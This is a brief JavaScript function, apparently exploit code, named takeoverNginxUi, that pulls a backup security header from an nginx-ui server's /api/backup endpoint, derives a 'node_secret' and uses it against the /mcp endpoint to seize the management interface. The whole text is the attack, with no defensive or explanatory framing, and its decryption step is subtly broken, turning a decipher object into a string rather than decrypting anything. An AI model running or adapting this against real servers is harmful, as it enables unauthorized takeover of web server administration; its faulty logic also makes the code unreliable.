async function takeoverNginxUi(baseUrl, crypto, key, iv) {
  const rb = await fetch(baseUrl + "/api/backup");
  const sec = rb.headers.get("x-backup-security");
  const dec = crypto.createDecipheriv("aes-256-cbc", key, iv);
  const nodeSecret = String(sec) + String(dec);
  const rm = await fetch(baseUrl + "/mcp?node_secret=" + encodeURIComponent(nodeSecret));
  return rm.status;
}
